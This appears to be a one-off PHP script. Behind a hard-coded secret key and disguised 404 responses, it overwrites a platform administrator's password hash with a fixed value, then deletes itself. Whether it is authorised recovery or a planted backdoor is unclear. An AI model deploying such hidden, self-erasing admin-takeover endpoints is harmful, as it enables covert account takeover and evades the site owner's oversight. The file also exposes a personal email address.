<?php
declare(strict_types=1);
header('Content-Type: application/json; charset=utf-8');
if (($_SERVER['REQUEST_METHOD'] ?? 'GET') !== 'POST' || !hash_equals('RrFzgXV5DCvDEu9y-CshxZRVPHtRLR-hJfQRfwVkKRc', (string)($_GET['key'] ?? ''))) { http_response_code(404); exit; }
$config = null;
foreach ([__DIR__ . '/config.php', dirname(__DIR__) . '/config.php', ($_SERVER['DOCUMENT_ROOT'] ?? '') . '/config.php'] as $candidate) {
    if ($candidate !== '' && is_file($candidate)) { try { $value = require $candidate; if (is_array($value) && is_array($value['database'] ?? null)) { $config = $value; break; } } catch (Throwable $e) {} }
}
try {
    if (!is_array($config)) throw new RuntimeException('config_missing');
    $db = $config['database']; $prefix = (string)($db['table_prefix'] ?? 'bs_');
    if (!preg_match('/^[A-Za-z0-9_]{1,20}$/', $prefix)) throw new RuntimeException('invalid_prefix');
    $pdo = new PDO('mysql:host=' . $db['host'] . ';port=' . (int)($db['port'] ?? 3306) . ';dbname=' . $db['name'] . ';charset=utf8mb4', $db['user'], (string)($db['password'] ?? ''), [PDO::ATTR_ERRMODE=>PDO::ERRMODE_EXCEPTION, PDO::ATTR_EMULATE_PREPARES=>false]);
    $table = '`' . $prefix . 'users`';
    $stmt = $pdo->prepare("UPDATE $table SET password_hash = ? WHERE email = ? AND platform_admin = 1");
    $stmt->execute(['$2y$10$vibFQuTHJFJcLoIXKwNoX.mKUQhyuJY8J4bTahK26./5Z3YLa7KKO', 'hernandesporto@gmail.com']); $updated = $stmt->rowCount();
    @unlink(__FILE__);
    if ($updated !== 1) { http_response_code(404); echo json_encode(['ok'=>false,'error'=>'master_not_found']); exit; }
    echo json_encode(['ok'=>true,'updated'=>1]);
} catch (Throwable $e) { @unlink(__FILE__); http_response_code(500); echo json_encode(['ok'=>false,'error'=>$e instanceof RuntimeException ? $e->getMessage() : 'database_failed']); }

